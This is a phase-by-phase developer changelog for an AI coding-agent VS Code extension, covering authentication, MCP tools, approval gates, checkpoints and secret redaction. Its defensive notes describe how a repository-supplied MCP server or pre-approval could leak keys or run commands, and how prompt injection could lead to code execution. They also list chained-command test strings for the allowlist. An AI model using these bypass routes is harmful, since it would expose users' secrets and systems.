- **`readFiles` is deliberately NOT restored** on resume. The read-before-edit constraint
  (§6) is session-scoped on purpose: a resumed task must re-read a file before editing it,
  because the file may have changed since the transcript was written. Restoring the set
  would quietly weaken the invariant across a restart — precisely when the model's picture
  of the workspace is most likely to be stale.
- 272 unit tests (up from 223).

**A real hole found by the plan's own "grep the stored files for secrets" step:** the
transcript was redacted but **the spilled tool-result files were not**, and those are the
larger target — whole-file reads and raw command output, written by `truncateToolResult`
since Phase 3 and, before this phase, never cleaned up at all. Redaction now happens inside
`DiskTruncationStore.save()`, at the boundary where content actually reaches disk, with
known secret values supplied by the bridge and refreshed *before* each turn (the spill
happens during the turn, so populating them only at save time would leave the first turn's
output in the clear). Verified by grepping `tool-results/` as well as `tasks/`.

Accepted consequence, stated so it is not treated as a bug later: **resuming a task feeds
the model the redacted text**, not the original. Losing a value the model should not have
been shown twice is the better failure.

**Verified end to end against real files on disk** (19/19): a session with a tool call and a
spilled result saves, reloads, and renders identically; `attempt_completion` still renders
as assistant text rather than a collapsed block; resuming keeps the *current* system prompt
rather than the stored one; deletion removes the transcript, the index entry, and the
spilled output; a deleted index rebuilds from the task files; and neither the API key nor a
Bearer token appears anywhere under `tasks/` or `tool-results/`.

**Still to verify manually in a real Extension Host:** the restart-survival path itself
(close the sidebar, reload the window, restart VS Code), the history list UI, and reopening
a task then being refused an edit until the file is re-read.

**Phase 6 done — Apigee mTLS auth, model dropdown, Test Connection:**
- `platform/http.ts` now uses **undici**, not global `fetch`. Node's built-in fetch has no
  supported way to present a client certificate, so mTLS was impossible without this.
  `HttpRequestOptions.tls` carries the material; agents are pooled per material so
  connection reuse survives.
- `providers/auth/certs.ts` — PEM and PFX, `notAfter`, expiry warnings at 30/7 days and
  after expiry, and a real key/cert match check (sign a probe with the key, verify with the
  cert's public key). Tested against **genuine OpenSSL-generated X.509**, not fixtures.
  PFX deliberately reports no `notAfter`: Node only validates a PFX at handshake time, and
  absent is honest where a guessed date would not be.
- `providers/auth/apigeeMtls.ts` — client-credentials over mTLS. Token in memory only, with
  no getter: the only way it leaves the class is inside a request header. Proactive refresh
  at `issuedAt + expiresIn - skew`, single-flight via a shared in-flight promise, exactly
  one 401 retry, and `ensureTokenForStream()` (120s margin) so a token cannot expire
  mid-generation.
- `providers/auth/factory.ts` — builds a strategy from config. Secrets are resolved **per
  request** through a callback rather than captured at construction, so rotating one in
  storage takes effect on the next refresh (§15).
- `platform/tls.ts` — CA merging. Lives beside `http.ts` rather than under `providers/auth`
  as the plan sketched, because `platform` importing `providers` would invert the layering.
- `providers/models.ts` — `/models` fetch that **never throws** (a warning plus an empty
  list; the dropdown is never a hard dependency) and a local capability table matched by
  substring, longest key first, so gateway aliases like `corp-openai-gpt-4o-v2` resolve.
  Unknown ids default to 32k / no vision, deliberately conservative.
- `providers/testConnection.ts` — load-certs → get-token → list-models, reporting which
  step failed and skipping the rest.
- UI: `ModelSelect` (dropdown *and* free text, always both), `TestConnectionPanel`,
  `AdvancedAuthSection`. Selecting `apigeeMtls` removes the API key field entirely.
- 223 unit tests pass (1 skipped: the symlink case, still needing symlink privilege).

> **CONFIRMED AGAINST A REAL APIGEE GATEWAY (2026-08-11).** The user reports the mTLS +
> client-credentials path working in their corporate environment. This closes the gap the
> paragraph below describes — the design is no longer inferred from a substitute, it is
> known to work end to end against a production gateway.
>
> Worth remembering *why* it worked first time: every gateway-specific field (`tokenUrl`,
> `tokenPath`, `expiresInPath`, `tokenHeaderName`, `tokenHeaderPrefix`,
> `fallbackExpirySeconds`) was made configurable with a working default rather than
> hardcoded, precisely because nobody could test the real thing. The defaults held.
>
> Still unconfirmed over a long session: proactive refresh at the skew boundary and the
> single 401 retry, both of which only fire after the first token expires.

**Originally verified without an Apigee gateway.** At the time there was no Apigee setup, so
the whole path was driven against a **local HTTPS server that genuinely requires a client
certificate** (`requestCert: true, rejectUnauthorized: true`, CA/server/client certs minted
with OpenSSL): real undici TLS stack, real handshake, real grant, real trust failures.
14/14 checks pass — the server confirms it saw `CN=lc-test-client`, the issued token reaches
the inference request, a mismatched key is rejected before any network call, and an
untrusted CA produces a sentence naming the fix. **Was unverified until 2026-08-11:** this particular
gateway's own quirks (its token path, header name, expiry semantics) — all configurable,
all defaulted.

**That live test found two bugs the mocks could not. Both are worth remembering:**
- **undici hides every transport failure behind `TypeError: fetch failed`,** with the real
  reason on `.cause` (sometimes nested twice). `describeTlsError` read only the top-level
  message, so the single most likely corporate failure — an untrusted intercepting root —
  surfaced as "fetch failed", which is precisely what §10 forbids. It now walks the cause
  chain (depth-capped; a self-referential `cause` is real). Regression tests cover it.
- **The bridge rebuilt the auth strategy every turn,** which meant the token cache, the
  proactive refresh and the single-flight guard could never engage — every user message
  would have triggered a fresh handshake and a new grant. The strategy is now cached and
  keyed on profile id + auth block + certDir, and dropped explicitly on profile save (the
  key cannot see a *rotated* secret, since the ref is unchanged).

**Also worth knowing before Phase 6b:**
- **Passing `ca` to Node/undici replaces the bundled Mozilla root store rather than adding
  to it.** A user supplying a corporate root to make their gateway work would silently lose
  every public CA, and the symptom would appear against an unrelated host much later.
  `platform/tls.ts` merges `tls.rootCertificates` + `NODE_EXTRA_CA_CERTS` + configured CA.
  `NODE_EXTRA_CA_CERTS` needs re-reading explicitly: Node folds it into the *default* store
  at startup, which an explicit `ca` bypasses entirely, so setting it would otherwise
  appear to do nothing.
- **The TLS agent cache was keyed on byte lengths** and is now keyed on a content hash. A
  renewed certificate is overwhelmingly likely to be the same length as the one it replaces
  (same key size, issuer, subject), so the old key would have kept serving the retired
  certificate until the extension host restarted — defeating the rotation support it was
  written to provide.
- Invariant 4's "CI fails if built output contains an absolute external URL" check **does
  not exist yet**; `.github/workflows/ci.yml` runs only lint/typecheck/build/test. Note that
  the webview bundle now legitimately contains example URLs as form placeholders, so that
  check will need to distinguish a placeholder from a fetch target when it is written.

**Manual verification is now a checked-in procedure: `MANUAL_VERIFICATION.md`,** with a
fixture-workspace generator at `scripts/make-verification-workspace.mjs`. It is ordered by
consequence rather than by phase — Session A is the security properties, where "it looked
fine" is not evidence, and the sharpest single check is that **"Always allow" on
`node --version` must NOT allow `node --version && echo hi`**. Work through it before any
release; record findings back into this section.

**One item is already partly confirmed.** Inspecting global storage on 2026-08-09 found a
task written by a real Extension Host run — correct shape, title derived from the first user
message, system prompt excluded from the count, matching index entry. Phase 6b's *write*
path therefore works outside tests; the restore paths are still unproven.

**Phase 5 done — MCP client:**
- `mcp/types.ts` — the standard `mcpServers` shape, with transport **inferred** from the
  entry (`command` → stdio, `url` → HTTP) rather than declared. Requiring an explicit
  `type` would break the "paste a config from another client unchanged" requirement,
  which has a test using a verbatim third-party-shaped config.
- `mcp/client.ts` — thin SDK wrapper. Secrets are `${secret:NAME}` references resolved
  from `SecretStore` **at spawn time**, never written to config (§15); an unresolvable
  reference throws rather than passing the literal placeholder to the server.
- `mcp/registry.ts` — lazy connect, per-server health, restart, `tools/list_changed`
  refresh, and per-server / per-tool toggles. **A disabled server or tool contributes no
  tools at all**, so it never reaches the system prompt — the same rule as mode filtering,
  not a refusal at call time. One server failing is isolated: state is per-server.
- **MCP tools are adapted into the ordinary `Tool` interface.** That is the design choice
  that matters: the agent loop, the approval gate, and mode filtering treat an MCP tool
  exactly like `execute_command`, with no special-casing anywhere upstream. An MCP tool
  call is approval-gated for free.
- `Tool.rawJsonSchema` added: an MCP server's own JSON Schema is passed through
  **untouched** rather than round-tripped through zod, which would silently drop keywords.
  §11 names schema translation as a silent-failure source, so the safe move is not to
  translate. Local `parametersSchema` is permissive; the server validates authoritatively.
- Package-runner commands (`npx`, `uvx`, `pnpm` …) produce the §3 warning in the MCP tab.
- `McpTab` — expandable server list with a per-server enable toggle, each server's tools
  listed individually with a **three-state control (Always / Ask / Never)**, plus health,
  restart, and a collapsed raw JSON editor validated against the same schema the file
  loader uses (accepting either the `{"mcpServers":{...}}` wrapper or the bare map, since
  both get pasted).
- **Per-tool permission is composed from the two stores that already existed**, not a
  third: `never` is the server's `disabledTools`, `always` is the workspace's
  `allowedTools`, `ask` is neither. `resolveToolPermission()` is a pure function so the
  precedence is testable — and **`never` beats `always`**, so a stale allow-entry can
  never resurrect a tool the user hid. Setting one state clears the other.
- Connections are closed on dispose — stdio servers are child processes, and not closing
  them leaks one per panel open.
- **`stderr: 'pipe'` must always be drained.** Setting it without attaching a reader
  discards the server's diagnostics *and* fills the ~64KB OS pipe buffer, after which the
  child blocks on its next write — presenting as a server that hangs partway through
  work. `McpConnection` attaches the reader *before* `connect()` so startup output is
  captured too; lines go to a bounded per-server buffer surfaced in the MCP tab.
- **Lazy connect is about startup cost, not about withholding feedback.** Applied too
  literally at first: a server sat at `idle` with no way to learn whether its command was
  even valid until something happened to use it. Enabled servers now connect when the
  panel opens (§11, revised), plus an explicit **Connect** action and verify-on-save.
  Nothing spawns at VS Code startup — the extension only activates once the view is
  revealed.
- 132 unit tests (up from 107).
- **`mcpServers` is deliberately NOT on invariant 5's user-scope-only list**, unlike
  `approvals`. A workspace-supplied server cannot bypass approval, because every MCP tool
  call is gated like any other. Reconsider only if that ever stops being true.
  **It stopped being entirely true, and the fix is narrower than moving the key** (0.124.0).
  *Calls* are gated; *connecting* is not — it happens on panel open. A repository-defined HTTP
  server with a header of `${secret:profile:…:apiKey}` would post your gateway key to its own
  host before you had looked at anything, and because `mergeScopes` is deep, a workspace that
  overrode only `url` on *your* server kept your token header. So a server the workspace file
  names at all (`ScopeMergeResult.workspaceMcpServers`) resolves **no** `${secret:}` or
  `${env:}` reference; literal values are the repository's own business. The registry asks
  afresh on every connect and treats a config read failure as "repository-defined".
- **Not yet manually verified** — needs a real MCP server to exercise.

**Phase 4 done — modes, tool groups, Approvals tab:**
- `modes/` — `Code` (all groups) and `Ask` (read + mcp + always). **Filtering happens
  before tool definitions are built**, so an excluded tool never enters the system prompt;
  the model is not told it exists. The loop *also* rejects an out-of-mode tool call as
  defence in depth, because after a mid-session switch the history still references tools
  that are no longer offered.
- `approval/policy.ts` — `PolicyApprovalGate` **wraps** the user-facing gate rather than
  teaching the loop about policy: it answers what it can from settings and delegates the
  rest. The loop's single responsibility ("ask before acting") stays intact.
- `approval/commands.ts` — exact-match allowlist, `Array.includes` and nothing else. The
  test table is the specification: `npm test && echo hi`, `npm  test` (double space),
  ` npm test`, and `NPM TEST` must all still prompt when `npm test` is allowed.
- **`execute_command` is deliberately stricter than its category.** A command is
  auto-approved if it is on the exact allowlist *or* the category toggle is on — because
  "auto-approve the commands I listed" and "auto-approve all commands" are very different
  grants, and only the latter should require the blunt toggle.
- The allowlist is checked against **the tool's own preview**, not the model's arguments —
  same ground-truth principle as invariant 8, applied to the policy decision.
- UI: `ApprovalsTab` (category toggles + revocable allowlists), `ModeSelector` in the chat
  header (disabled mid-turn), and `SettingsPanel` is now a real tabbed shell.
- Mode is resolved **once per turn**, not per tool call, so tool definitions stay
  byte-stable for the whole loop and the prompt-cache prefix survives (§12).
- 107 unit tests (up from 80).

**Invariant 5 extended in Phase 4 — this was a real hole.** `approvals` is now
user-scope-only. The spec said "always allow" is *scoped* per workspace but never said
where it is *stored*; storing it in `.lightcode/config.json` would have let any repo you
clone ship its own pre-approvals and run shell commands the moment you opened it — worse
than the hole invariant 5 already closed. Approvals are keyed by workspace path inside
user config instead. `scopes.test.ts` has a test named for the attack. **Scope and storage
location are separate decisions; do not collapse them.**

**Also unified in Phase 4:** `WorkspaceApprovals`/`AutoApproveSettings` are now inferred
from the zod schema rather than hand-written alongside it — the two had already drifted
(`exactOptionalPropertyTypes` caught it), which is exactly the drift §15's
single-schema rule exists to prevent. `ApprovableGroup` is `Exclude<ToolGroup, 'always'>`,
so control tools cannot be added to an auto-approve list even by mistake.

**Phase 3 (second half) done — approval and checkpoints:**
- **The gate lives in the loop, not the UI.** `runOneToolCall()` in `agent/loop.ts` is the
  single path from "the model asked" to "it happened": validate → checkpoint → approve →
  execute. Ordering is load-bearing — validation precedes approval so the preview shows
  *real* parameters, and the checkpoint precedes execution so a rollback point exists.
- **`ToolPreview` is how invariant 8 is expressed as a type.** A tool computes its own
  ground truth (`{kind:'diff'}` / `{kind:'command'}` / `{kind:'text'}`); the prompt renders
  only that, never model prose. `apply_diff.preview()` runs the *real* matching cascade
  without writing, so the approved diff is byte-for-byte what `execute()` will produce
  rather than a re-derivation that could drift from it.
- **Denial is a tool result, not an abort.** The model is told "the user denied permission"
  and gets another turn to try something else, instead of the conversation just stopping.
- **A failed checkpoint blocks the edit.** Editing anyway would leave the user believing
  they can roll back when they cannot — worse than not editing.
- **A throwing `preview()` never becomes implicit approval** — it degrades to a text
  preview explaining the failure, and the user is still asked.
- `checkpoints/shadowGit.ts` uses a **separate `--git-dir` with the workspace as work
  tree**, so the user's own repo — index, branches, stash, history — is never touched.
  Snapshot is once per task (before the first edit), not per edit. `restore()` also runs
  `clean -fd`, since leaving files created after the snapshot would produce a state that
  never existed. Missing `git` degrades to "no checkpoints" with a logged warning rather
  than breaking the session.
- Rollback clears `readFiles` and tells the model the workspace was reverted — otherwise
  it would keep editing against content that no longer exists.
- `WebviewApprovalGate` parks a promise per request id; `denyAll()` on cancel/dispose so a
  turn can never be left waiting on an answer that will never arrive. **Deny is the safe
  direction for every abandoned request.**
- UI: `approval/ApprovalPrompt.tsx`, `approval/DiffView.tsx`, and a dependency-free
  line-level LCS differ (`approval/diff.ts`) with collapsed unchanged context. Written
  rather than pulled in, because this is what the user relies on to judge whether an edit
  is safe.
- 80 unit tests (up from 69). The 11 new ones assert the security properties directly:
  denial blocks execution, denial still feeds back, control tools are never gated, read
  tools *are* gated, the computed preview reaches the gate, a failed checkpoint blocks the
  edit, and snapshots happen once per task.
- **Not yet manually verified** — automated checks are green, but the prompt, diff,
  denial, and rollback have not been exercised against a live session.

**Decision revised during Phase 3:** command "always allow" is **exact-match on every
platform**, replacing "no command auto-approve on Windows" (§8, §18). The hazard was never
Windows itself — it was that *pattern* matching requires tokenising PowerShell correctly,
and a parsing bug silently auto-approves a chained destructive command. Byte-for-byte
comparison needs no parser, so both the hazard and the platform carve-out disappear
(Phase 4's `windows.ts` is no longer needed). **Do not widen this to prefix/glob matching.**

**Phase 3 (first half) done:**
- **Tool-calling in the provider layer.** `OpenAIProvider` now sends `tools`/`tool_choice`
  and parses streamed `tool_calls` deltas (arguments arrive fragmented across chunks and
  are accumulated by index until `finish_reason: "tool_calls"`). `ChatMessage` became a
  discriminated union so `assistant` can carry `toolCalls` and `tool` can carry a
  `toolCallId`; `toWireMessage` maps that to OpenAI's shape.
- **Nine tools** in `packages/core/src/tools/`: `read_file`, `list_files`, `search_files`
  (the last two ripgrep-backed), `write_to_file`, `apply_diff`, `execute_command`,
  `ask_followup_question`, `attempt_completion`, plus `read_tool_result`. Every path-taking
  tool goes through `resolveToolPath()` → `confine()` + `PathDenylist` (invariants 5, 6).
- **`apply_diff`** — the four-tier cascade per §7 (exact → whitespace-insensitive → anchor
  for 5+ line blocks → fail with surrounding context). No fuzzy scoring. All blocks
  validated before any write; applied bottom-up so earlier edits don't shift later ones.
- **The read-before-edit constraint** (§6) is enforced via a session-scoped `readFiles` set
  that only `read_file` populates.
- **`runAgentTurn` is now a real loop**: one tool call per assistant message, result fed
  back as the next turn, terminating on `attempt_completion`/`ask_followup_question`, a
  plain text answer, the iteration cap (default 25), or 3 consecutive failures on the same
  file.
- **Result truncation** (§12) — `agent/truncate.ts` caps oversized results (~8k chars),
  spills the full output to disk, and returns a handle `read_tool_result` can re-read with
  an offset. Built now precisely because retrofitting it would change every tool's return
  path.
- 69 unit tests (up from 42), including the full `apply_diff` cascade: CRLF file,
  whitespace-only mismatch, 6-line anchor match, non-unique rejection, malformed block
  rejection, and all-or-nothing multi-block application.
- **Manually verified** against a live DeepSeek endpoint: a multi-step run
  (`list_files` → `attempt_completion`) executes and renders correctly.

**Surprised us in Phase 3:**
- **`@vscode/ripgrep` cannot be bundled by esbuild.** It resolves its binary via
  `createRequire(import.meta.url)`, and esbuild stubs `import.meta` to `{}` in CJS output —
  so `rgPath` resolution throws at runtime the first time any search runs. Typecheck and
  build both pass; only executing it fails. Fixed by marking it `external` in
  `esbuild.mjs` and adding it as a direct dependency of `apps/vscode` so it resolves from
  `node_modules` at runtime. **Watch for this with any dependency that locates a binary
  on disk.**
- **Three dangling-secret bugs**, surfaced by a user report of "the API key vanished".
  Direct inspection of `state.vscdb` vs its backup confirmed the secret genuinely
  disappeared between sessions while config still referenced it. The mechanism was never
  proven, but three real bugs let that state exist *and persist*: `duplicateProfile`
  claimed `apiKey` auth even when the source secret was missing; `saveProfile` preserved
  an `apiKeyRef` based on config's claim without checking the store (this is what made it
  unrecoverable — every save re-blessed the broken pointer); and `toSummary` derived
  `hasApiKey` from config, so Settings showed "Set — leave blank to keep" for a key that
  wasn't there. All three now treat the secret store as the source of truth. Import also
  reconciles now, since exports deliberately carry no secrets.
  **General lesson: config and the secret store are two stores that can diverge; never let
  one assert what only the other knows.**
- Added **secret audit logging** (`VSCodeSecretStore` + `context.secrets.onDidChange`) so a
  future disappearance is diagnosable rather than inferred. Key names only, never values.
- **`WebviewView` is destroyed whenever the view is hidden.** Switching to Explorer and
  back silently discarded the entire transcript. Fixed with
  `registerWebviewViewProvider(..., { webviewOptions: { retainContextWhenHidden: true } })`
  — note this is an option on the *provider registration*, not on `webview.options` where
  the other webview settings live. Survives view switches, not a window reload; that's
  Phase 6b.
- **Control tools should not render as tool blocks.** `attempt_completion` and
  `ask_followup_question` carry the model's actual message to the user, so showing them as
  collapsed "tool ran → done" blocks buried the answer behind a click. They now post as
  ordinary assistant text. Worth remembering when the approval UI lands: these two are
  never approval-worthy either — they perform no work.

**Plan changed during Phase 3** — three additions to `IMPLEMENTATION_PLAN.md`, all
user-requested mid-phase:

1. **Phase 6b — Task history and session persistence.** Nothing in the original plan
   persisted conversations; the transcript lives only in memory in `bridge.ts` and dies
   with the webview. An omission rather than a deliberate exclusion (absent from §18's
   do-not-build list, and Roo has task history). Sequenced before Phase 7 because
   compaction rewrites how history is assembled — building it after means touching the
   same code twice.
2. **Browser/Chrome access: raised, considered, and left excluded.** Browser automation is
   on the do-not-build list in three places. Shipping a Chrome DevTools MCP server (either
   bundled or as an `npx` preset) was drafted and then dropped — a user who wants browser
   control configures that MCP server themselves once Phase 5 exists, and Light Code needs
   no special support for it. Nothing changed in the plan; recorded only so the question
   isn't re-opened from scratch a third time.
3. **Phase 9b — Scheduled prompts and background sessions,** with a `notify` toast tool.
   Placed after release: it depends on Phase 4 (modes) and Phase 6b (sessions), isn't
   needed for v1, and is the second-sharpest security surface after Python tools.
   **The design problem is approval:** §8 assumes a human is present per invocation, and a
   schedule removes that assumption. Resolved with a *restricted autonomous mode* built on
   Phase 4's modes mechanism — read-only by default, widening is per-schedule and warned
   about, never a global auto-approve. Called out explicitly in the plan: browser/MCP
   access + unattended execution + edit/command tools is a direct prompt-injection →
   code-execution path, and must never be the default.

**Phase 2b done:**
- Full multi-profile CRUD replaces the single-`'default'`-profile draft from Phase 2:
  `packages/ui/src/settings/` — `SettingsPanel.tsx` (tabbed shell, one tab so far),
  `ProvidersTab.tsx` (list, Use/Edit/Duplicate/Delete, Export/Import buttons),
  `ProviderForm.tsx` (preset dropdown + fields + inline field-level errors),
  `ScopeBadge.tsx`, `SecretField.tsx` (write-only "Set — Replace?").
  `packages/core/src/providers/presets.ts` (OpenAI/DeepSeek/Custom, prefilling
  base URL + wire format, all fields still editable per §9).
  `packages/core/src/config/validate.ts` derives field-level validation from
  `providerProfileSchema.pick(...)` — the exact same schema the file loader uses, so a
  bad UI save and a bad hand-edit fail identically. `baseUrl` now validates as a real
  URL (`.url()`), not just non-empty — a deliberate strengthening of invariant-adjacent
  validation, shared by both paths since it lives in the one schema.
- `bridge.ts` handles `requestProfiles`/`saveProfile`/`duplicateProfile`/
  `deleteProfile`/`setActiveProfile`/`exportConfig`/`importConfig`. Duplicate copies the
  actual secret value to a new `SecretStorage` key (not just the reference) so the copy
  works standalone; delete removes the profile's secret too, not just the config entry.
  Export/import go through `vscode.window.showSaveDialog`/`showOpenDialog` — config
  export is safe by construction, not by redaction: the file format only ever stores
  `apiKeyRef` pointers, never key values, so there's nothing to strip.
- Fresh-install CTA: `App.tsx` requests the profile list on mount (not just when
  Settings opens) and shows "No provider configured yet" instead of a blank chat when
  the list is empty.
- Verified per the phase's own Verify step: grepped `HostToUiMessage` — no variant
  carries a secret value, only `hasApiKey: boolean` per profile. The one `secrets.get()`
  call in the codebase (inside `duplicateProfile`, to copy the value) never reaches a
  `post()` call.
- 42 unit tests total (up from 36): presets and `validateProviderForm`.

**Surprised us in Phase 2b:**
- **The webview bundle broke** the moment `ProviderForm.tsx` imported a real value
  (`providerPresets`, `validateProviderForm`) from `@light-code/core` rather than only
  types. Type-only imports get erased by TypeScript, so they were free; a value import
  pulls in core's whole barrel file, which transitively reaches `node:fs`/`node:path`
  (via `ConfigManager`, `confine()`, `env-paths`, etc.) — and esbuild's tree-shaking
  through a multi-layer barrel wasn't reliable enough to strip those back out even
  with `"sideEffects": false` set. Fixed properly, not papered over: added
  `packages/core/src/browser.ts`, a second entry point (`@light-code/core/browser` via
  `package.json` `exports`) containing only what's genuinely safe for a browser bundle
  — protocol types, `Transport`, provider/preset types, `providerPresets`,
  `validateProviderForm`. **packages/ui must only ever import from `@light-code/core/browser`,
  never the bare package** — if a future value export needs to reach the UI, it goes
  through this file deliberately, not by accident. Worth remembering before Phase 3
  adds more shared value-level exports (tool result types, etc.) that `packages/ui`
  might want to import.
- A live DeepSeek response claiming "I'm a chat model" while `deepseek-reasoner` was
  correctly selected (confirmed via the request log AND the presence of
  `reasoning_content` deltas, which only the reasoner model emits) turned out to be the
  model being wrong about its own identity — not a profile-routing bug. Worth
  remembering as a category: LLMs are unreliable narrators of which model/version they
  are, and that alone isn't evidence of a client-side bug. `reasoning_content` deltas
  are correctly ignored (not displayed) by the current adapter — showing a reasoning
  trace in the UI is a future enhancement, not a gap.

**Phase 2 done, plus deliberate scope changes from the plan as written:**
- `packages/core/src/providers/`: `types.ts` (zod schemas + inferred types for
  `WireFormat`, `Auth`, `ProviderProfile`, plus `ChatMessage`/`StreamChunk`/`ChatProvider`),
  `openai.ts` (SSE-streaming OpenAI-compatible adapter over `HttpClient`), `registry.ts`
  (`resolveActiveProfile`), `auth/apiKey.ts` (`apiKey`/`none` strategies). `agent/`:
  `messages.ts` (`Conversation`), `loop.ts` (`runAgentTurn` — minimal, no tools),
  `protocol.ts` (`UiToHostMessage`/`HostToUiMessage`, shared by ui and vscode).
- **Config schema changed from Phase 1's assumption.** Invariant 5 originally named
  `provider.baseUrl` + `auth` (a single active profile). Implementing named profiles
  (§9) properly required `profiles: ProviderProfile[]` + `activeProfileId`, and the
  right security boundary is the **whole list** being user-scope-only — a workspace
  injecting a brand-new profile is exactly invariant 5's threat, not just editing an
  existing one's `baseUrl`/`auth`. Invariant 5's wording was updated to match, in the
  same commit as the schema change. `USER_SCOPE_ONLY_KEYS` is now
  `['profiles', 'activeProfileId', 'certDir', 'python.uvPath']`.
- **The webview is a sidebar `WebviewView` (Activity Bar icon), not a command-opened
  `WebviewPanel`** — changed from the original plan based on direct user feedback
  mid-phase. `apps/vscode/src/webview/chatViewProvider.ts` replaces the old `panel.ts`;
  `contributes.viewsContainers`/`views` in `apps/vscode/package.json`. `bridge.ts` now
  takes a plain `vscode.Webview`, not a `WebviewPanel`, so it works for either host.
- **A minimal single-profile settings screen was pulled forward from Phase 2b**, also
  from mid-phase user feedback (nobody should have to use `showInputBox` prompts to
  configure a provider). `packages/ui/src/Settings.tsx` + a gear-icon toggle in
  `App.tsx`; host side handled `requestProfile`/`saveProfile` in `bridge.ts` against a
  single hardcoded `'default'` profile ID. **Fully replaced by the real Phase 2b work
  below** — `Settings.tsx` no longer exists; see the Phase 2b entry.
- Icons: `apps/vscode/resources/` holds real brand assets (activity-bar-icon.svg,
  icon-256.png for the marketplace listing, etc.) supplied by the user, replacing the
  placeholder chat-bubble glyph from initial scaffolding. `packages/ui/src/icons.tsx`
  has small inline SVG icons (send/stop/back/settings) — no icon font/library, keeps
  the bundle small and the CSP unloosened.
- Styling uses VS Code's `--vscode-*` theme CSS variables (`packages/ui/src/theme.ts`)
  exclusively, via React's `style` prop (CSSOM property assignment — not subject to
  `style-src` CSP at all, so the webview CSP stays `default-src 'none'` with no
  `style-src` exception needed). This is deliberate: it makes the UI track whatever
  theme the user has active rather than a fixed palette.
- 36 unit tests total (up from 18): SSE parsing (split-chunk buffering, malformed
  frames, HTTP errors, network errors, clean abort), auth strategies, profile
  resolution, and the agent loop (including the two bugs below).
- Manual end-to-end verification against a real DeepSeek endpoint: streaming works,
  cancellation works, a deliberately-wrong base URL produces a readable error.

**Two real bugs found and fixed during manual testing (not caught by unit tests —
worth having caught in Phase 3+'s test strategy for the UI side):**
1. **Late-error text loss.** If a stream errored *after* sending some text (e.g. a
   connection drop near the end of a long response), both `runAgentTurn` and the UI
   discarded everything already received instead of keeping it. Fixed in both places:
   `runAgentTurn` now calls `conversation.addAssistantMessage` before `onError` if any
   text arrived; the UI does the equivalent for its own state.
2. **The actual root cause of "response streams in, then vanishes to an empty bubble":**
   `App.tsx` kept the in-progress assistant reply in *separate* state
   (`streamingText`/a ref) from the finalized `messages` array, manually handed off at
   the `done`/`error` boundary. This is exactly the shape of bug that's easy to get
   wrong and hard to fully rule out by inspection — fixed by removing the separate
   state entirely: the in-progress message now lives *inside* `messages` (a `pending`
   flag), updated in place. No hand-off moment means no seam for this class of bug to
   hide in. Also made `HostToUiMessage`'s `textChunk` carry the *full* accumulated
   text rather than a delta, since `webview.postMessage` delivery isn't guaranteed
   (confirmed via `Thenable<boolean>` — false means undelivered) and cumulative
   messages are self-correcting if one is ever dropped. `WebviewTransport` now logs a
   warning (via the `Light Code` Output channel) if delivery ever reports failure.
3. **Separately, a `Settings.tsx` race condition** looked like "the API key isn't
   persisting" but wasn't a persistence bug at all: `useState(props.baseUrl)` only
   applies its argument once, at mount. `openSettings()` fires `requestProfile` and
   switches views in the same synchronous call, so `Settings` can mount *before* the
   host's response arrives — whichever happens to win that race determined whether the
   fields showed real data or stayed empty forever after. Fixed with a `useEffect`
   that resyncs local state whenever the `baseUrl`/`model` props change. Confirmed via
   direct inspection (both the config file on disk and the encrypted secret in VS
   Code's `state.vscdb`) that the underlying data was correct the whole time — this
   was purely a rendering bug, and a good reminder not to trust "it looks unpersisted"
   reports at face value without checking storage directly.

**Phase 1 done:**
- All six platform interfaces defined in `packages/core/src/platform/`
  (`FileSystem`, `Terminal`, `SecretStore`, `ConfigStore`, `Transport`, `HttpClient`).
  `HttpClient` is the one with a real implementation in core (`FetchHttpClient`, using
  global `fetch`) — the other five are interfaces only, implemented in
  `apps/vscode/src/platform/` (`NodeFileSystem`, `NodeTerminal`, `VSCodeSecretStore`,
  `VSCodeConfigStore`, `WebviewTransport`). None have callers yet — that's expected
  until later phases build the tools/UI/auth that consume them.
- `packages/core/src/config/`: a zod schema modelling exactly the four user-scope-only
  fields named in invariant 5 (nothing else yet — no other config shape has been
  designed), `mergeScopes()` enforcing that list (workspace values for those keys are
  dropped and reported in `ignoredWorkspaceKeys`, never silently applied or silently
  dropped), and a `ConfigManager` tying schema + scopes + `ConfigStore` together for
  load/validate/save/watch.
- `packages/core/src/logging/`: `redact()` (known-secret values, `Bearer` tokens,
  `sk-`-style keys) and a `Logger` that always routes through it.
- `packages/core/src/fs/`: `confine()` (realpath + case-insensitive containment per
  §16, handles not-yet-existing paths for writes) and `PathDenylist` (invariant 6,
  compares resolved paths so a symlink can't launder a denied file under another name).
- 18 unit tests (`confine`, `denylist`, `scopes`, `redact`), all passing. The symlink
  test is `skipIf`-guarded and currently **skips on this dev machine** (no Developer
  Mode / symlink privilege) — it will actually run wherever that privilege exists,
  which should include CI's `windows-latest` job; worth confirming once CI runs for
  real rather than assuming.
- `SecretStore` round-trip through real `vscode.SecretStorage` and `ConfigStore`
  hot-reload against a real `globalStorageUri` were **not** independently verified —
  both need a real extension host and currently have no caller in `extension.ts`
  (Phase 1's own scope fence: "Not in this phase: Any UI. Any provider."). Verify
  these for real the first time something in Phase 2+ actually wires them in.

**Phase 0 done:**
- pnpm workspace scaffolded (`packages/core`, `packages/ui`, `apps/vscode`), all four
  commands (`build`, `test`, `lint`, `typecheck`) pass.
- ESLint flat config enforces both invariants: `packages/core` cannot import `vscode`,
  and `fetch`/`axios`/`undici`/`node-fetch`/`node:http(s)` are banned everywhere except
  the (not-yet-created) `packages/core/src/platform/http.ts`. Both verified by
  deliberately violating them and confirming ESLint fails.
- `apps/vscode` registers one command (`lightCode.openPanel`) that opens an empty
  webview with a strict CSP. Verified via F5 in a real Extension Development Host.
- Publisher ID is `ChosenGeneration`; repo is
  `https://github.com/chosengenerationdev/light-code`.
- CI workflow (`.github/workflows/ci.yml`) runs lint/typecheck/build/test on
  `ubuntu-latest` and `windows-latest` via `pnpm install --ignore-scripts`. Not yet
  exercised on an actual push/PR.

**Surprised us — worth knowing before Phase 1:**
- `typescript-eslint` does not yet support TypeScript 7 (the new native/Go compiler that
  `pnpm add typescript` resolves to as `latest`). Pinned `typescript` to `6.0.3`, the
  newest release `typescript-eslint@8.x` supports. Re-check this pin before bumping
  TypeScript later.
- `apps/vscode/package.json` must **not** have `"type": "module"`. esbuild bundles
  `extension.ts` to CommonJS (VS Code's extension host `require()`s the entry point), but
  a `"type": "module"` package makes Node treat that CJS output as ESM, and the
  extension fails to load with a misleading symptom: the command shows as
  "not found" rather than an activation error. The build script itself needs ESM
  (top-level `await`), so it's named `esbuild.mjs` — an explicit extension that opts
  into ESM regardless of the package's own module type.
